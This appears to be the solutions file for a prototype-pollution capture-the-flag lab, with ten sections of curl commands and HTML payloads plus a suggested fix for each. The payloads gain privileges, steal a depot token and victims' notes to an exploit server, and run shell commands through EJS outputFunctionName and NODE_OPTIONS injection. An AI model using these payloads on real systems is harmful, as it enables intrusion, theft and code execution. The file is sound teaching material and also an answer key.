# Solutions · Prototype pollution (Heirloom)

Spoilers. Flags are random for every new container, so this file shows the requests that get
each one. `tests/solve.py` does the same.

Heirloom: `http://127.0.0.1:8460` · Exploit server: `http://localhost:8461`

Run this once. It moves to a scratch folder and defines the helpers.

```bash
B=http://127.0.0.1:8460; E=http://localhost:8461
cd "$(mktemp -d)"
J='Content-Type: application/json'
flag() { grep -o 'FLAG{[^}]*}' | sort -u; }
restart() { curl -s -o /dev/null -X POST "$B/$1/restart"; until curl -s -f -o /dev/null "$B/$1/"; do sleep 0.5; done; }
log() { curl -s "$E/_/state.json"; }
send() {
  curl -s -o /dev/null "$E/_/clear" -d ''
  curl -s -o /dev/null "$E/_/save" -d 'path=/go' --data-urlencode "body@$2"
  curl -s -o /dev/null "$E/_/deliver" -d "victim=$1" -d 'path=/go'
  sleep 9
}
```

`restart ROOM` gives a room a new JavaScript world and waits for it. `send WHO FILE` stores a
page on the exploit server, sends somebody to it and waits for the visit. `log` prints what
reached the exploit server and `flag` keeps the flags of whatever is piped into it.

| # | Challenge | The mistake | What gets it |
|---|-----------|-------------|--------------|
| 1 | The committee decides | a field-by-field copy assigns `__proto__` | `{"__proto__":{"keyholder":true}}` |
| 2 | Everybody is a curator | a merge that walks into `__proto__` | `{"__proto__":{"curator":true}}` |
| 3 | A key every object has | my value is the name of a property | `?key=__proto__` |
| 4 | Never again | the fix only knows one word | `{"constructor":{"prototype":{…}}}` |
| 5 | The sign at the gate | a path setter, and a file name nobody set | `__proto__.partial` |
| 6 | Friday's collection | bracketed fields, and a base URL nobody set | `prefs[__proto__][baseUrl]` |
| 7 | Hazel's notes | the page parses its address into objects | `?__proto__[catalogue]=data:…` |
| 8 | Rowan's bench | an allow-list that is a plain object | `#constructor[prototype][onerror]=1` |
| 9 | Another program | inherited variables go to the child | `NODE_OPTIONS` with `--import` |
| 10 | Three forbidden words | words compared with `===`, and EJS 3.1.6 | `[["__proto__"],"outputFunctionName"]` |

---

## 1 · The committee decides

```bash
curl -s -o /dev/null -c me.txt "$B/own/"
curl -s -o /dev/null -w '%{http_code}\n' -b me.txt "$B/own/vault"
curl -s -b me.txt -X PATCH -H "$J" -d '{"keyholder":true,"name":"Mal"}' "$B/own/api/card"
curl -s -b me.txt -X PATCH -H "$J" -d '{"__proto__":{"keyholder":true}}' "$B/own/api/card"
curl -s -b me.txt "$B/own/vault" | flag
```

`update()` copies my fields onto my card one at a time and skips `id`, `tier` and `keyholder`.
`JSON.parse` makes `__proto__` an ordinary key of the body, so the loop reaches it, and
`card['__proto__'] = {...}` is not an ordinary assignment: it gives my card a new prototype.
The card has no `keyholder` of its own, so it inherits mine. Nobody else's card changed.

**Fix:** copy the fields you expect, by name, instead of everything except a few.

## 2 · Everybody is a curator

```bash
curl -s -o /dev/null -c me.txt "$B/curator/"
curl -s -b me.txt -H "$J" -d '{"__proto__":{"curator":true}}' "$B/curator/api/list"
curl -s -b me.txt "$B/curator/greenhouse" | flag
curl -s "$B/curator/greenhouse" | flag
restart curator
```

`merge()` goes into every key that is an object on both sides. `member['__proto__']` is
`Object.prototype`, an object, so the merge goes in and writes `curator` there. `delete
changes.curator` looked at the top level only. The fourth line has no cookie at all: a visitor
the room has never seen is a curator too, and stays one until the restart.

To see it without reading the source: `{"__proto__":{"status":418}}` and then a broken body
(`{"a":`) is answered with 418 instead of 400, and `{"__proto__":{"json spaces":9}}` indents
every JSON answer of the room.

**Fix:** skip `__proto__`, `constructor` and `prototype` at every level, or merge into objects
made with `Object.create(null)`. Better: validate the body against a schema and do not merge.

## 3 · A key every object has

```bash
curl -s "$B/keyring/api/stock?key=gh-0000"
curl -s "$B/keyring/api/stock?key=__proto__" | flag
```

Nothing is polluted. The key is looked up with `terminals[key]`, and a plain object answers
to more names than the two that were put in it: `__proto__`, `constructor`, `toString`. The
check only asks whether something came back.

**Fix:** `Object.hasOwn(terminals, key)`, or a `Map`.

## 4 · Never again

```bash
curl -s -o /dev/null -c me.txt "$B/constructor/"
curl -s -b me.txt -H "$J" -d '{"__proto__":{"steward":true}}' "$B/constructor/api/plot"
curl -s -o /dev/null -w '%{http_code}\n' -b me.txt "$B/constructor/ledger"
curl -s -b me.txt -H "$J" -d '{"constructor":{"prototype":{"steward":true}}}' "$B/constructor/api/plot"
curl -s -b me.txt "$B/constructor/ledger" | flag
restart constructor
```

This merge skips the key `__proto__`. It still goes into anything that exists on the target,
and `holder.constructor` exists: it is `Object`, whose `prototype` is the same object the
skipped key led to.

**Fix:** the three names, not one. And only go into what the target owns
(`Object.hasOwn(target, key)`).

## 5 · The sign at the gate

```bash
curl -s -H "$J" -d '{"key":"__proto__.partial","value":"../../../var/lib/heirloom/signpost/almanac.txt"}' "$B/signpost/api/settings"
curl -s "$B/signpost/sign" | flag
restart signpost
```

`set()` splits the name at the dots and walks down from the settings, so `__proto__.partial`
writes `partial` on `Object.prototype`. The page of the sign builds an empty `layout` and reads
`layout.partial || 'footer.html'` from the folder of partials. Now there is a `partial`, and
it climbs out of the folder.

**Fix:** refuse the three names as steps of a path. And read options you own:
`Object.hasOwn(layout, 'partial')`.

## 6 · Friday's collection

```bash
curl -s -o /dev/null "$E/_/clear" -d ''
curl -s -o /dev/null "$B/courier/book" --data-urlencode 'address[street]=1 Mill Lane' --data-urlencode 'address[town]=Leek' --data-urlencode 'parcel[weight]=2' --data-urlencode "prefs[__proto__][baseUrl]=$E"
T=$(log | grep -o 'Bearer depot_[0-9a-f]*' | head -1)
echo "$T"
curl -s -H "Authorization: $T" "$B/courier/api/manifest" | flag
restart courier
```

`grouped()` turns `a[b][c]=v` into nested objects, and `prefs[__proto__][baseUrl]` walks from
a fresh object into `Object.prototype`. `tell()` is called with empty options and posts the
booking to `options.baseUrl || DEPOT` with the depot's token. The request arrives at the
exploit server, `Authorization` header included, and the manifest takes that token.

**Fix:** no objects with a prototype for parsed input, and no fallbacks through the prototype:
a default belongs in the code, not in `||`.

## 7 · Hazel's notes

```bash
cat > hazel.html <<END
<!doctype html>
<script>
var code = "fetch('/finder/api/notes').then(r => r.text()).then(t => navigator.sendBeacon('$E/notes', t))";
location = '$B/finder/?q=bean&__proto__[catalogue]=data:text/javascript,' + encodeURIComponent(code);
</script>
END
send hazel hazel.html
log | flag
```

`finder.js` reads the address with `deparam()`, which builds nested objects from the brackets:
`?__proto__[catalogue]=…` writes on `Object.prototype` in Hazel's browser. A few lines below,
`partner` is an empty object and `partner.catalogue`, if there is one, becomes the `src` of a
script. A `data:` URL is a script. It runs on Heirloom's origin with Hazel's session, reads
her notes and sends them to the exploit server.

**Fix:** `URLSearchParams` for the address. And `Object.hasOwn(partner, 'catalogue')` before
loading anything.

## 8 · Rowan's bench

```bash
cat > rowan.html <<END
<!doctype html>
<script>
var note = "<img src=x onerror=\"fetch('/potting/api/bench').then(r => r.text()).then(t => navigator.sendBeacon('$E/bench', t))\">";
location = '$B/potting/?note=' + encodeURIComponent(note) + '#constructor[prototype][onerror]=1';
</script>
END
send rowan rowan.html
log | flag
```

The note is cleaned against two lists, and `onerror` is on neither. `fragment()` parses what
follows the `#` and throws away any name with `__proto__` in it, but it only makes what is
undefined: `out.constructor` is `Object`, its `prototype` is defined, and `onerror` lands on
`Object.prototype`. The list of attributes is a plain object, so `ATTRIBUTES['onerror']` is
now `"1"` and the cleaner lets the attribute through.

**Fix:** a `Set` for each list, and a real sanitizer instead of a hand-written one.

## 9 · Another program

```bash
JS="import{readFileSync}from'fs';console.log(readFileSync('/var/lib/heirloom/report/vault.txt','utf8'))"
P=$(printf '%s' "$JS" | base64 | tr -d '\n')
curl -s -H "$J" -d "{\"__proto__\":{\"NODE_OPTIONS\":\"--import=data:text/javascript;base64,$P\"}}" "$B/report/api/preferences"
curl -s "$B/report/run" -d batch=2026-04 | flag
restart report
```

The preferences are merged like the seed lists. `/report/run` starts `germinate.js` with
`execFile` and `env: {...process.env, BATCH}`. When Node starts a program it walks that object
with `for…in`, so a `NODE_OPTIONS` on the prototype becomes a variable of the child. The child
is a `node`: it obeys `--import` and loads my module before the report. The output of the
child is the page.

**Fix:** besides the merge: give a child an environment built on `Object.create(null)`, with
the variables it needs and no others.

## 10 · Three forbidden words

```bash
curl -s -H "$J" -d '{"key":"__proto__.outputFunctionName","value":"x"}' "$B/label/api/settings"
curl -s -H "$J" -d '{"key":[["__proto__"],"outputFunctionName"],"value":"x;return process.mainModule.require(`child_process`).execSync(`id; cat /var/lib/heirloom/label/vault.txt`).toString();x"}' "$B/label/api/settings"
curl -s "$B/label/print" -d variety=x -d sown=y | grep -o 'uid=[^<]*'
curl -s "$B/label/print" -d variety=x -d sown=y | flag
restart label
```

`set()` refuses a step that is `__proto__`, `constructor` or `prototype`, comparing with
`includes()`. A name can be a list of steps, and a step can be a list too: `["__proto__"]`
equals none of the words, and `at[["__proto__"]]` is `at["__proto__"]`, because a key is
turned into text when it is used. That is the way in.

The gadget is the template engine. EJS 3.1.6 builds a function from the template and writes
its option `outputFunctionName` into the code of that function. The room renders with empty
options, so the option is inherited, and what I put in it runs in the room's process when the
next label is made.

**Fix:** check that every step is a string before comparing it. And update EJS: 3.1.7 refuses
an `outputFunctionName` that is not an identifier.
